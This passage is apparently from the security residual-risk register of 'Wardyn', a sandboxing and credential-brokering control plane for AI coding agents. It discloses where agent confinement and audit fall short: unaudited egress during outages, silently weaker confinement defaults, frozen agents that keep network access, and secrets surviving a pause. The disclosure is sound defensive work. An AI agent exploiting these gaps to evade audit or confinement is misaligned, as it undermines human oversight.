    - So the decision door carries the same rule as a second bound, answering `409` and CAS-cancelling a terminal run's approval rather than deciding it.
    - Both together mean a stranded row is decided by nobody; neither alone would.

45. **A deployment can be told that an arbitrary HTTP server IS AWS IAM Identity Center, and nothing downstream can tell.**
    <details><summary>Details</summary>

    - `WARDYN_AWS_SSO_ENDPOINT_OVERRIDE` re-points both SSO services — the containerized `aws sso login`, every `bedrock_sso` run's captured-credential exchange, the SSO egress allow-list entries and the dispatch-time `CreateToken` URL — at one operator-named base URL, `http://` included.
    - It exists because the alternative was worse.
    - Without it, "a member signs in on Kubernetes and their run gets THEIR OWN credentials" could be tested only against a real AWS tenant, so it was tested nowhere.
    - And an untested credential path is a larger risk than a disclosed hatch.
    - The bounds are real but they are bounds, not a closure.
      - It is refused unless `WARDYN_ALLOW_TEST_ENDPOINTS=true` is ALSO set, it WARNs on every boot naming itself a test hatch.
      - It is boot-time-only (no `SiteConfig` field, so no live API write can reach it).
      - It moves only `AWS_ENDPOINT_URL_SSO`/`_SSO_OIDC` and never the global `AWS_ENDPOINT_URL`.
      - And the value is validated to be a scheme-bearing, credential-free, query-free URL.
    - What stays open is the whole of what it does.
    - An operator who sets both vars has pointed a real SSO login at a server that can record the device flow and hand back credentials of its choosing.
    - Wardyn cannot distinguish that server from AWS — no SSO operation Wardyn uses is signed (all four are `authtype: none`), which is exactly why the fake works.
    - The same acknowledgement unlocks a second thing.
    - A model provider's `bedrock.base_url` may be plain `http://` (`validateModelProviders`, [`internal/api/model_providers.go`](../internal/api/model_providers.go)), so model-plane traffic — and, in bearer mode, the credential riding it — travels in cleartext to whatever that URL names.
    - Treat both as production-forbidden, not production-discouraged.
    - See [`internal/api/awssso_endpoint.go`](../internal/api/awssso_endpoint.go), [`internal/api/model_providers.go`](../internal/api/model_providers.go) and [docs/ENV.md](../docs/ENV.md).

    </details>

46. **A model call can be PARKED for minutes, and a re-auth request outlives the hold that raised it.**
    <details><summary>Details</summary>

    - When a captured AWS SSO session lapses mid-run, the proxy holds the sandbox's `GetRoleCredentials` request while its owner signs in again, instead of failing it ([`internal/egress/proxy/credhold.go`](../internal/egress/proxy/credhold.go)).
    - A live run's session is renewed before it lapses ([`internal/api/awssso_renewer.go`](../internal/api/awssso_renewer.go)), so the hold is raised only for one that could not be renewed.
    - The hold is bounded — one workflow per approval per run, at most `maxReauthHolds` (8) workflows per run.
    - Each is bounded by `WARDYN_CREDENTIAL_REAUTH_TIMEOUT` (default 600 s, clamped `[10s, 1800s]`) and by the sandbox SDK's own tolerance, which Wardyn does not control.
    - An SDK with a shorter request timeout than the budget gives up first, and the knob exists to be lowered below it.
    - Three things are deliberately NOT closed.
    - (a) **The parked request is not a paused agent.**
      - The agent's tool call is simply slow, and a client that disconnects loses the turn exactly as it does today.
      - Wardyn never claims a held call will resume, only that the sign-in is what a resume needs.
    - (b) **The approval row outlives the hold on purpose.**
      - When the budget ends, the call fails with a modelled `UnauthorizedException` and a `credential:reauth-timeout` decision row, and the PENDING row stays.
      - The sign-in is still wanted, and the 24 h sweeper or the run's terminal cascade closes it.
      - So a PENDING `credential_reauth` row is evidence a sign-in was asked for, never evidence a request is still parked.
    - (c) **`portal.sso.<region>` is one more host whose plaintext the proxy sees** for the runs that carry this lane.
      - That is exactly one host, exactly one port, only with a paired injection grant, authored at dispatch from the run's own credential, never from the sandbox.
      - The proxy sees `GetRoleCredentials`/`ListAccountRoles`, never the model call.
    - `WARDYN_AWS_SSO_PROXY_INJECT=off`, which restored the 0.7.5 behaviour, was removed in 0.10.0: wardynd refuses to boot with it (`refuseAWSSSOProxyInjectOff` in [`cmd/wardynd/boot_posture.go`](../cmd/wardynd/boot_posture.go)), so this host is no longer optional for the lane.

    </details>

47. **0.7.8: the shipped default policy floor moved CC2 -> CC1, and an unspecified run's confinement class is now live-probed rather than a static policy field.**
    <details><summary>Details</summary>

    - A run naming no `confinement_class` resolves to the organisation's default class when that class is offered at or above the policy floor, else to the STRONGEST class the runner actually advertises at or above the floor (`defaultBarrier` and `strongestAdvertisedAtOrAbove`, [`internal/api/runs_policy.go`](../internal/api/runs_policy.go)).
    - And — the residual — **a person on a host with gVisor or Kata installed may deliberately REQUEST a weaker installed class than the old CC2 floor would have allowed**, down to CC1, provided it still clears the deployment's own floor (unchanged: an explicit request below the policy minimum or an admin-set floor still 422s byte-identically).
    - This is an explicit, per-run choice, never the default — with no organisation default set, offered and at or above the floor, the default resolves to the strongest advertised class, never merely the floor.
    - The second half: because the advertised set is live-probed (`Runner.Capabilities`) rather than read from a static field, **a runtime that disappears between two runs (a gVisor package removed, a RuntimeClass unregistered) silently LOWERS the default for the next unspecified request rather than refusing it**.
    - The run still launches, just at a weaker class than the previous one got, with no error to notice.
    - This is why `run.create`'s audit row ([`docs/AUDIT-ACTIONS.md`](../docs/AUDIT-ACTIONS.md)) carries `confinement_source` (`requested`/`defaulted`).
    - It is the one place that distinguishes "the caller asked for CC1" from "CC1 is what today's runner had to offer," which an `enforced` value of CC1 alone cannot say on its own.

    </details>

48. **A database writer can put a stored credential BACK, and the local key sits beside the data (0.7.12, envelope v1).**
    <details><summary>Details</summary>

    - Envelope v1 binds each row to its own `(owned_by, name)` and makes forgery need the key-encryption key (§4), but three things stay open.
    - (a) **A restored row still opens.**
      - A superseded or deleted row copied back — from WAL, a replica or a backup — into the SAME `(owned_by, name)` passes its binding and unwraps while that key-encryption key lives.
      - So a Replace, a delete and every future erase are reversible by a database writer until the key is rotated past the old wrap (`wardynd -rotate-age-key`).
      - A database writer is already super-admin equivalent (`role_mappings`, asset 8), so this is disclosed, not engineered around.
    - (b) **Under the default, `local` KEK**, whoever holds both the database (or a backup) and `WARDYN_AGE_KEY` reads every value, offline and unlogged.
      - A deleted or erased credential (`DELETE /people/{principal}/credentials`, or the daily expiry sweep) still decrypts from any earlier backup while both exist.
      - The erasure horizon is the deployment's backup retention, not the API call.
      - **A key service that keeps the KEK away from the database has shipped for three providers.**
        - `WARDYN_KEK=transit` moves the wrap to Vault or OpenBao's Transit engine, which narrows this to residual 49(c)'s shape — a Vault-side actor, not a database reader alone — rather than closing it.
        - And `WARDYN_KEK=azurekv` moves it to Azure Key Vault, with what (d) leaves open.
        - And `WARDYN_KEK=awskms` moves it to AWS KMS, with what [the operations page](../docs/operations/secrets-and-keys.md#key-service-aws-kms) says.
          - `kms:Decrypt` on the key plus a database read opens every credential, so the key policy names the wardynd role and no other principal.
          - Each wrap's encryption context is an unsalted SHA-256 of the row's binding. CloudTrail records it in clear, so someone with CloudTrail access who can guess an owner and credential name can confirm the pair.
          - Rows stay bound to the configured key's ARN. A multi-Region replica in another region is a different ARN and gives no failover.
          - `AWS_ENDPOINT_URL` and `AWS_ENDPOINT_URL_KMS` are operator-controlled, and an endpoint that ignores the context fails the boot probe.
        - Azure Key Vault as a plain external secret STORE has also shipped and inherits this residual unchanged, since Wardyn does no at-rest cryptography of its own on a row held there.
        - `WARDYN_KEK_REQUIRED` guarantees that new writes are wrapped by a key service. Rows written earlier under the local key stay wrapped by it until `wardynd -rewrap` moves them.
          - `/setup/status` reports their count as `kek_local_rows`. A deployment that must prove no local-key row exists checks that row, or the `-rewrap` result.
    - (c) **Metadata stays in the clear:** who holds which named credential, and since when, is readable to anyone who can read the table.
    - (d) **Under the Key Vault KEK** (`WARDYN_KEK=azurekv`, `azurekv.KEK`), four things stay open.
      - **`keys/sign` is at least as powerful as `keys/unwrap`:** a principal with `sign` on the signing key and write on the database plants a boot key, forges admin sessions with it, and reaches every credential through the console.
        - So every principal with `sign` on the vault is credential-equivalent — the custom role, Key Vault Crypto User and Crypto Officer alike — and the vault dedicated to Wardyn is load-bearing, not hygiene.
        - Crypto Officer is a full-trust role: it can also import a signing-key version whose private key it holds, rotate and disable keys.
      - **By default boot keys and credentials share one Entra identity and one key pair**: a leaked identity token, or the vault's crypto operators, can unwrap both and sign (so forge) both.
        - The platform split (`WARDYN_AZURE_KEK_KEY_PLATFORM`, residual 49(d)) gives the boot keys a pair and an identity of their own.
      - **One key pair per deployment.**
        - The bind names the vault host and both key names but not the install, so two Wardyn databases on the same vault and key names accept each other's rows for the same `(owned_by, name)`.
        - That is (a)'s restored row, restored from another install.
        - A shared vault is fine; shared key names are not.
      - **The RSA wrap is exposed to a future quantum adversary, and the ES256 binding is classical:** a database backup taken now could have its data keys unwrapped by a future adversary who can factor the public modulus.
        - The local key and Transit (AES-256) do not have this exposure.
        - **An opt-in oct-HSM wrap removes the RSA** (`wardyn/kek/azurekv/v2`): a new wrap holds no RSA, and `kek_wrap_quantum_vulnerable` stays until no RSA or unclassifiable row remains, the inventory read succeeds, and the link is observed hybrid (wardynd sees only its own TLS session, so behind a TLS-terminating proxy that is the hop to the proxy). Not live-qualified by the project; the operator qualifies it.
        - **The binding keeps its ES256 signature**, checked locally before any unwrap, an integrity check, not the data key's confidentiality. Backups taken before a migration stay RSA-wrapped, and the plaintext data key crosses TLS to the key service, which wardynd observes but does not control.
      - (a) holds unchanged: a restored row opens until its wrapping-key version is disabled in Key Vault.
    - (e) **Crypto-erasure (`WARDYN_PRINCIPAL_KEYS=on`, envelope enc_version 3, 0.8.6)** narrows (b) for the rows it covers, and for no others.
      - A person's credential written with it on has its data key under that person's own `cred` principal key.
      - And an erase destroys that key, so this database cannot read the row on any replica at its next use, nor a copy of the credential row put back into it, because the destroyed key stays recorded here. A principal key row restored from before the erase, or a whole backup, makes the credential readable again (below).
      - **The scope is exactly the v3 rows.**
        - A v1 row, a row written while the setting was off, an external-store pointer (the value lives in the organisation's store), the operator namespace and the boot keys are only deleted.
        - And `credential.erase` reports the two apart (`crypto_erased`, `deleted`).
      - **The backup horizon moves, it does not vanish.**
        - A destroyed `principal_keys` row restored from a backup before the tombstone unwraps while the wrapping key's version lives (the shape of (a)).
        - So an erase does not reach a backup taken before it: that person's v3 rows can be read from the backup while the key-encryption-key version that wrapped their principal key is available.
        - It reaches the backup only when the backup is gone or that version can no longer be used. Retiring a version is the operator's step in the key service, and only as final as the service makes it: a Transit `min_decryption_version` can be lowered again, AWS KMS has no versions to retire, and `-rotate-age-key` keeps the old local key as `<key-file>.bak` until it is deleted.
      - **Metadata stays in the clear:** who held a credential, and when, is still in the table (c).
      - **A live run keeps what it already holds,** and whatever was sealed for it under the destroyed key (its masking copies) is undecryptable after a restart.
        - The run is uncovered, which fails closed and is disclosed.
      - **An erase and a concurrent write (0.9):** each person has an erase generation in Postgres.
        - A fenced write shares a transaction with a `FOR SHARE` read of that counter, and an erase advances it under the row lock. Either the write commits first and the erase deletes it, or the erase commits first and the write is refused (`409` `credential_erased_during_write`).
        - The counter holds a number and a time, never a credential.
        - The row outlives the erase on purpose. It keeps the subject id, the counter and the time of its last change, because deleting it would reset the counter to 0 and let a write that began before the erase land.
        - A request to remove every trace of a subject id from the database has to treat this row as a table of its own.
        - Residual: a store with no generation falls back to in-process locks (`write_fence` `locks_only`), and a pre-upgrade daemon in a mixed fleet is unfenced.
      - **Outside every erasure scope (0.9):** the `created_by` and `updated_by` columns of organization runner pools and remote-hosted runners keep their name.
        - So does an Azure DevOps token row of their runs that is still live at the erasure: the sweep needs it to revoke the token. An erasure run again after the token is revoked or expired removes it.
        - The `runner_pools` scope deletes `principal_prefs` and `ui_run_layouts`.
      - **Who a name is (0.9):** every route that erases, deletes or assigns by name resolves the name once, through `PrincipalsNamed`.
        - The order is: an exact principal (sign-in, admin-created person, API-token owner, workspace owner); then `entra:<tenant>:<object>` from recorded ids; then the principal case-folded; then, only for a name with an `@`, every recorded email together.
        - Two principals in a tier, or an unreadable directory, refuses; nothing falls through to a guess.
        - A reserved non-person name (the admin token, `local:`, `device:`, a portal delegate or the local operator) is refused `422` `reserved_principal` on both erase routes.
        - Audit-seal aliases and a governance row's email column count only when the directory names them as this person alone.
        - Residual: a namespace no directory records can be shadowed, for an `@` name, by another person's email claim; the self-erase check matches claim-text aliases, so a person who claims a security admin's email cannot be erased by that admin (another security admin or the admin token can); SCIM deprovisioning still builds its own forms from claim-text emails.
    - (f) **Key domains (`WARDYN_KEY_DOMAINS_FILE`, 0.8.6)** narrow what a leaked domain key exposes.
      - A person assigned to a domain has their principal keys wrapped under that domain's key, so a database dump plus one domain's key opens that domain's keys and no other's.
      - **A database writer who rewrites the `key_domain_assignments` rows moves a subject's FUTURE writes into a domain whose key the attacker holds.**
        - They cannot declare a domain (domains come from the deploy file alone), cannot read what was already written.
        - And they cannot move an old generation (a reassignment applies to the next one, and nothing is re-wrapped into another domain).
        - The mitigations are four-eyes on the two assignment writes, the audit row each API change writes (`key_domain.assignment.set`, `key_domain.assignment.delete`), and the 30-day `/setup/status` row that reports assignment changes.
        - A write made straight to the table leaves no audit row of its own.
      - **A domain's Vault role separates only a leaked token.**
        - A domain without its own role is reached by the credential role, and the wardynd process holds every domain's access, so a compromised process still exposes everything.
      - **A stale group fact** places a background write (a token refresh) in the domain the person's last verified login chose, until they sign in again.

    </details>

49. **One age key guards every stored credential AND the daemon's own signing keys: one key, one shared blast radius.**
    <details><summary>Details</summary>

    - `WARDYN_AGE_KEY` (or `WARDYN_AGE_KEY_FILE`) is the root of all Postgres secret-store encryption (`internal/secretstore/pg`): the age identity rows are encrypted under, or, with envelope encryption, the input the local KEK is HKDF-derived from.
    - Two things are stored under it in the same table.
    - First, every credential kept in the secret store: model API keys, forge tokens, SSH keys, captured AWS SSO sessions.
    - Second, process-global keys that `loadOrCreateSecret` ([`cmd/wardynd/boot_keys.go`](../cmd/wardynd/boot_keys.go)) mints on first use, among them:
      - the embedded-identity ES256 signing key (`wardyn-signing-key`), always present, which signs every run-identity token (SVID) and the ground-truth sensor token;
      - the OIDC session-cookie HMAC key (`wardyn-session-key`), only when an OIDC issuer is configured;
      - the SSH gateway host key (`wardyn-ssh-host-key`), only when `WARDYN_SSH_LISTEN` is set;
      - the UI-sandbox relay-cookie HMAC key (`wardyn-ui-session-key`), only when `WARDYN_UI_SANDBOX_LISTEN` is set;
      - the AI gateway identity key (`wardyn-gateway-identity-key`), only after the first save that turns identity on;
      - the AI gateway client certificate CA (`wardyn-gateway-client-ca`), beside that key. An attacker who holds it can sign a certificate naming any run; a gateway that also checks the token still refuses a call with no valid token;
      - the audit checkpoint signing key (`wardyn-audit-receipt-key`), unless `WARDYN_AUDIT_CHECKPOINT_INTERVAL` is `0`. An attacker who holds it can forge checkpoints; those already sent to your sinks stay as signed.
      - the audit checkpoint hybrid key (`wardyn-audit-receipt-hybrid-key`), beside it, on a replica that can sign hybrid. An attacker who holds it can forge the ML-DSA half of a `/3` checkpoint. A restore that lacks the row mints a new pair; if the newest stored checkpoint is a `/3` signed under the lost pair, a signer stops until the row is restored and it restarts.
    - An attacker who holds the age key and a read of that table (the DSN, a backup or a replica) therefore holds all of it at once.
    - That means every stored credential in cleartext and run-identity tokens the broker accepts.
    - Wherever those features are on, it also means a console session forged for any human (admin included), forged UI relay cookies, the SSH gateway's identity and gateway tokens naming anyone.
    - The age key alone, without the ciphertext, decrypts nothing.
    - **Not under the age key:** the admin token, the OIDC and directory client secrets, and the DSN.
      - These boot secrets are read from env or their `_FILE` twin, and each is its own blast radius (the admin token is full API admin by itself).
    - `-rotate-age-key` re-encrypts every row, or rewraps every row's data key, under a new identity.
    - It does not re-key the boot keys: their plaintext survives a rotation, so a compromise that happened before the rotation still covers them.
    - **What narrows it:** (a) **local mode:** `WARDYN_PLATFORM_KEY_FILE` supplies a second age identity from which alone the boot keys' key-encryption key is derived (`local/platform:` vs `local/cred:` on each row).
      - Once it is set, no key the age key derives opens a boot key row, so a stolen age key forges nothing.
      - It is optional, the move onto it is `wardynd -rewrap -rewrap-adopt-boot-keys`, and that move is the one moment the age key vouches for the boot keys.
      - A pre-envelope boot key found beside the platform key is refused at boot rather than converted under it, so the only adoption is the operator's.
      - Unset, the residual stands and `/setup/status` shows `platform_split`.
    - (b) **store mode:** the boot keys live under `platform/` in the organisation's store.
      - With ONE Vault role that separates audit and filtering only (the one token reaches both), and the recommended second role (`WARDYN_VAULT_ROLE_PLATFORM`) separates the privilege.
      - Azure Key Vault has no per-name policy, so there the split is tags and audit only.
      - In store mode the organisation's vault operators hold the boot keys too (design K11), and can forge what this residual lists.
    - (c) **Transit mode** (`WARDYN_KEK=transit`): the age key protects nothing once `wardynd -rewrap` has moved every row, and boot refuses while it is still set with no row under it.
      - The residual moves to Vault.
      - With ONE Transit key and ONE Vault role, that role's token (or Vault's operators) unwraps the boot keys and the credentials alike and can forge what this residual lists.
      - The split: `WARDYN_VAULT_TRANSIT_KEY_PLATFORM` (chart `secretStore.vault.transitKeyPlatform`) wraps the boot keys under a second Transit key that only `WARDYN_VAULT_ROLE_PLATFORM` reaches, and `WARDYN_VAULT_TRANSIT_KEY` wraps the credentials as the credentials role.
      - A leaked credentials-side token, with or without the database, then unwraps no boot key, and a serving wardynd opens no boot key that token planted.
      - It opens a boot key under the platform key alone and refuses one wrapped under the credential key.
      - The one command that moves a boot key off another key, `wardynd -rewrap`, adopts one only when the operator passes `-rewrap-adopt-boot-keys`, which says that no boot key has been adopted yet.
      - So adoption is an operator step taken once.
      - A planted row met without that flag aborts the run by name, and one met beside boot keys already on the platform key is refused even with it (audited as `secret.rewrap` `refused`).
      - The operator's word is the trust root: an operator who passes the flag over a planted row, say after the attacker deleted the real boot keys, adopts it.
      - The same holds the other way for a leaked platform token and the credentials.
      - What the split does not do: the wardynd process holds both tokens, so a compromise of the process still reaches both.
      - It holds only while the credentials role's Vault policy leaves the platform key out, which Wardyn cannot check.
      - And the move onto the platform key (`wardynd -rewrap -rewrap-adopt-boot-keys`), like the move off it (`-rewrap-retire-platform-key`), is one more moment at which one key vouches for the boot keys.
      - What neither setup lets anyone do from the database alone is pass one wrap off as another's.
      - Each wrap's `associated_data` binds `kek_id`, owner and name, so a wrap moved to another row, or to the other key, does not unwrap.
    - (d) **Key Vault mode** (`WARDYN_KEK=azurekv`): with ONE key pair and ONE Entra identity, that identity's token (or the vault's crypto operators) wraps, signs and unwraps the boot keys and the credentials alike.
      - And `sign` plants a boot key (residual 48(d)).
      - The split mirrors Transit's: `WARDYN_AZURE_KEK_KEY_PLATFORM` and `WARDYN_AZURE_KEK_SIGNING_KEY_PLATFORM` (chart `kek.azurekv.keyPlatform` and `kek.azurekv.signingKeyPlatform`) wrap and sign the boot keys under a second pair that only a second Entra identity (`WARDYN_AZURE_CLIENT_ID_PLATFORM`, chart `secretStore.azure.clientIdPlatform`) reaches.
      - And the first pair wraps the credentials.
      - A leaked Entra access token for the credential identity, with or without the database, then wraps, signs and unwraps no boot key, and a serving wardynd opens no boot key that token planted.
      - It opens a boot key under the platform pair alone and refuses one under the credential pair.
      - Boot refuses a platform wrapping key, signing key or client id that equals its credential counterpart, compared on the normalised identity (lowercase vault host and key name; client ids case-insensitively).
      - So a spelling that differs only by case does not defeat it.
      - Adoption and retirement are (c)'s operator steps (`-rewrap-adopt-boot-keys`, `-rewrap-retire-platform-key`), with the same trust root: the operator's word.
      - What the split does not do: under workload identity both client ids exchange the same projected service-account token.
      - So it defends against a leaked Entra access token for the credential identity, not against a leaked service-account token or a compromised wardynd process, which reaches both.
      - It holds only while the platform identity's role assignment is scoped to the platform keys and the credential identity has none on them, which Wardyn cannot check.
      - And `sign` on the platform signing key plants boot keys, so the platform identity, and any Key Vault role that grants `sign` on those keys, is credential-equivalent.
    - (e) **AWS KMS mode** (`WARDYN_KEK=awskms`): one KMS key wraps the boot keys and the credentials alike, and a Transit or Key Vault platform key beside it is refused at boot, so no split narrows this. The AWS identity with `kms:Decrypt` on that key, with the database, forges what this residual lists.

    </details>

50. **Deprecated m′ enrolment (0.8): a device's self-reported audit rows are LINK-verified, not COMPLETENESS-verified (issue #103).**
    - #50–#52 apply only to a member-mode desktop enrolled with `WARDYN_ORG_URL`, deprecated in 0.9 and removed in 1.0. Client mode has one audit writer; its residuals are #70, #73 and #77.
    - `handleDeviceAuditIngest` refuses a batch that does not extend the device's chain (`chain_mismatch`), so a received row is never altered or reordered; a row never sent is invisible.
    - A root member can delete local rows before the forwarder reads them. A genesis batch is recorded as `device.audit.chain_reset`, the only completeness evidence.

51. **Deprecated m′ enrolment (0.8): a device credential reaches only rows about itself.**
    - The `wdd_` bearer `deviceAuth` resolves to a device scoped to `/api/v1/devices/{id}/*`, never a run. Its holder can push fabricated rows for that device until `DELETE /api/v1/admin/devices/{id}`.

52. **Deprecated m′ enrolment (0.8): an unacknowledged tail of a device's chain can be re-chained undetectably.**
    - The organisation witnesses a row once it acknowledges it; ingest checks each link and that seq increases (`invalidFederatedRow`), not that seqs are contiguous.
    - So a root member can re-chain everything after the last acknowledged head, an offline backlog of any length included.

53. **Freeze pauses the agent's processes, not its access — "paused" is an availability lever, not an added confinement boundary.**
    - `Freezer`'s docker implementation (`FreezeSandbox`/`ThawSandbox` in [`internal/runner/docker/driver_network.go`](../internal/runner/docker/driver_network.go), long-holds RL-6) is `ContainerPause`/`ContainerUnpause` on the AGENT container only: every process in its cgroup gets the freezer-cgroup equivalent of SIGSTOP.
    - Nothing about its filesystem, network namespace, established connections, or anything already resident in its environment changes.
    - A frozen agent sits exactly where a running one would, reachable to anyone who already had host or daemon access.
    - The proxy sidecar is deliberately never frozen (so it keeps renewing its token and answering egress decisions), so a frozen run is not "off the network" either.
    - Verified only on runc/cgroup v2 today (`runsc`/Kata report unsupported rather than assume an unproven control).
    - The shipped caller is the control plane's pause sweep (`pauseRun` in [`internal/api/run_pause.go`](../internal/api/run_pause.go)): it freezes a run that has had an approval waiting for a quarter of an hour, or that is idle past its `pause_idle_after_sec` limit, on a confinement class whose freeze the runner reports as supported.
    - It records its intent, freezes the agent, then marks the run paused. A decided approval, or a person thawing it to open a shell, resumes it.
    - The freeze changes nothing listed above: the agent's files, network namespace and any host or daemon access to it stay as they were, and the proxy keeps running.
    - A stopped pause is the credential boundary a freeze is not (`revokeAtPause` in [`internal/api/run_pause_revoke.go`](../internal/api/run_pause_revoke.go)): it refuses the run's old token at every credential door, ends run-long credential approvals and revokes what the run minted. Three things outlast it, by decision:
      - **A secret already in the sandbox** (`file_secret`, `ssh_key`, `env_secret`, a copied `git_pat`) stays there. The files are kept so the agent can resume, and a copy it made cannot be found. The stopped agent cannot use it; one copied out works until it is rotated at its source.
      - **A credential with nothing to revoke it at** (`git_pat`, `ssh_key`, `api_key`) gets an audit row only. The value is the stored secret itself, which other runs may use, so a pause must not change it.
      - **An approved, unused single-use approval** stays approved. A pause does not take back an approver's answer; the resumed run can mint with it once, on its new token. End the run to stop it.
    - Residual #55 covers reach over a run once it is paused or revived.

54. **A control-plane outage leaves a window of egress with no durable audit.**
    - The proxy's token renewer gives up asking for a fresh token after an hour of failures and keeps running "on a dead identity, visibly" (`runTokenRenewerTuned` in [`internal/egress/proxy/renew.go`](../internal/egress/proxy/renew.go)) rather than stopping, deliberately.
    - So a brief blip never kills a run over one missed heartbeat.
    - Every egress decision the proxy makes in that window is still evaluated against its last-loaded policy — nothing here widens what the proxy would forward.
    - But the row that would normally land in wardynd's append-only audit log cannot.
    - wardynd is the thing that is down.
    - Once the control plane returns, the lapsed-token sweep marks the run lost as `outage` and stops its proxy (`stopLostSandbox` in [`internal/api/run_lost.go`](../internal/api/run_lost.go)), which closes the window going forward, but nothing backfills what the sandbox reached while it was open.
    - Bounded to at most the outage's own duration — but for that bounded window, "every decision is audited" is not true.
    - A run placed on a runner (0.9) keeps the same window and spools its decisions instead: residual #77.

55. **Revive re-asserts the run's OWNER's authority, not the caller's — which means any admin, not a scoped operational role, can act on every run in the deployment.**
    - Reviving a run, restarting it in bulk, and extending its end are each gated owner-or-super-admin, and the handler re-derives the OWNER's own current governance-profile denies before touching anything (`reviveCeiling` in [`internal/api/run_placement_revive.go`](../internal/api/run_placement_revive.go)).
    - An admin's click never grants a member's run more than that member already holds.
    - What is not scoped is REACH.
    - Keeping a fleet's runs alive — revive, bulk restart, and extending a run's end — is available to every super admin over every user's run.
    - That is with no separate "operational continuity" capability a deployment could hand to a narrower role.
    - Tearing a run down early is scoped differently: a security admin already has that axis, on any run in the deployment (`POST /runs/{id}/kill`, gated by `ownsRunOrAdmin` in [`internal/api/helpers.go`](../internal/api/helpers.go), which admits `isSecurityOperator`).
    - It is keeping a run alive that no narrower role can do.
    - The action is fully audited with both the actor and the owner as `subject` (`run.revive`, [`docs/AUDIT-ACTIONS.md`](../docs/AUDIT-ACTIONS.md)), so misuse is visible after the fact; nothing today narrows who holds the button in advance.
    - A run stored with the background experience has no interactive door (terminal, interactive exec, SSH, the UI gateway and desktop). The doors read the stored experience after entry authorization, so no principal, an admin included, can open one of them (`run_background_only`), and a revive keeps the experience. One command door stays open: REST exec (`POST /runs/{id}/exec`) runs a command in it for whoever may enter the run, unless its governance profile refuses it.

56. **A revived or restarted run keeps its ORIGINAL agent image — revive never re-pulls or rebuilds it.**
    - A proxy-only revive (a control-plane outage) touches only the proxy sidecar; a revive after a reboot restarts the SAME, already-created agent container rather than recreating it from the current agent image.
    - A run that started on an image later found to carry a vulnerability, or superseded by a patched build, stays on the old one through any number of revives.
    - The only way off it is to end the run and start a new one.
    - This is a property of what revive is FOR (continuing the same agent process or conversation across an outage or reboot), not an oversight, but it means "the deployment is on the current release" does not extend to a long-kept run's agent container.

57. **A kept run's writable-layer disk footprint is not reclaimed until its grace expires, and nothing surfaces how much that is.**
    - An ended or lost run is deliberately kept — its agent container stopped, not removed (its proxy is removed, residual 59) — for up to `WARDYN_ENDED_RUN_GRACE` (default 7 days).
    - Every byte that run's agent wrote to its container's own writable layer sits on the host disk for the whole grace window.
    - And nothing on the run's page or in the admin runs list reports it today.
    - An operator sizing host disk for "however many runs are live" can be surprised by however many are merely kept.
    - A fleet of long-running, frequently-ended runs under a generous grace is the case this compounds; surfacing disk used on the run page is a tracked follow-up, not yet shipped.

58. **On the ordinary Kubernetes substrate a run cannot be kept, revived, restarted or paused — each is an optional `Runner` capability that substrate does not implement.**
    - So an ordinary k8s run's end and limits still fire on schedule but every other long-holds behavior degrades to an immediate, non-resumable teardown.
    - `SandboxEnder`, `ProxyReviver`, `SandboxStarter` and `Freezer` (all in [`internal/runner/runner.go`](../internal/runner/runner.go)) each document the same shape — a router in front of a substrate without the interface returns that interface's own `Err*Unsupported` sentinel.
    - And the control plane's fallback for an end is to stop the run outright rather than keep it.
    - This is a substrate gap, not a policy choice: an ordinary k8s deployment gets none of "kept for a grace window," "revived after an outage," "resumed after a reboot," or "paused when idle."
    - The optional, experimental agent-sandbox mode with `k8s.agentSandbox.keep.enabled` ([B13a](#b13a--agent-sandbox-controller-vs-run)) adds keep and revive, and restart with current limits, for a run that can be kept: an interactive run with a kept work folder and a `claude-code` or `codex-cli` agent. Any other run on it ends as it does without keep.
    - It keeps the work folder and the run's Secret, and it loses running programs and memory. It trusts the controller and the runs namespace's `sandboxes` and `endpointslices` writers, and it is not a Kubernetes freeze: no Kubernetes substrate pauses a run in place.
    - Every one of those needs a durable, re-attachable unit of storage and identity that a stopped or evicted pod does not provide, which is also why user-drive persistence is the prerequisite direction for closing this rather than a k8s-specific reimplementation of each behavior individually.
    - See [Kubernetes: known gaps](../docs/operations/kubernetes-known-gaps.md) and [keep and revive](../docs/operations/kubernetes-agent-sandbox.md#keep-and-revive).

59. **A run's rendered proxy config — its run token, per-run MITM CA private key and (when configured) the operator's upstream-proxy credential — is held in two places: the running proxy's memory, and one sealed database row.**
    <details><summary>Details</summary>

    - Since #1176 no container holds it at rest.
    - On Docker the driver writes the config to the proxy's stdin once at start (`WARDYN_PROXY_CONFIG_STDIN`, [`internal/runner/docker/driver_proxy_revive.go`](../internal/runner/docker/driver_proxy_revive.go)), so neither the container's config nor its environment carries it.
    - And a stopped proxy started again by hand gets none and exits non-zero.
    - When a run is kept (ended, or lost to a reboot or an outage) its proxy is stopped and removed, not kept.
    - A revive rebuilds the proxy from the `run_proxy_configs` row (migration 0093, [`internal/api/run_proxy_config.go`](../internal/api/run_proxy_config.go)): the rendered config sealed with AES-256-GCM under the `wardyn-run-config-key` boot key and bound to its run.
    - That key is kept in the secret store like every boot key, so the secret store's own key-encryption key (local, Vault Transit, or the organisation's store) protects it.
    - And a rewrap or rekey moves it with the rest.
    - The row is deleted when the run goes terminal (the shared terminal tail and the kill), with a purge at boot and on the orphan sweep's cadence as the backstop for a delete that failed.
    - The kept run's token is also refused at every `/internal` door (`authz.denied`, `run_kept`), so a copy of it mints, injects and decides nothing.
    - What remains: an actor with the database AND the secret store's key can open any live or kept run's config, the same actor who can already open every stored credential.
    - An actor with Docker-daemon or host access can still read a RUNNING proxy's memory, the pre-existing process-memory residual.
    - On Kubernetes the config reaches the sidecar through a per-run Secret and an in-memory volume (#688) and on the ordinary substrate a run is not kept at all (residual 58), so the Secret's life is the run's. With the optional keep mode a kept run's Secret stays until the run is revived or torn down.
    - It is not re-created from the row.
    - On a Mac with `macos_vm_inspection_ca` on, the runner re-issues this CA under the Mac's own, limited to the hosts the run's proxy terminates; see the macOS VM inspection CA residual (#99).

    </details>

60. **A stored key keeps working for a bounded time after it is revoked, rotated, or refused at the store — up to the injection TTL plus a transient-failure grace, never indefinitely.**
    <details><summary>Details</summary>

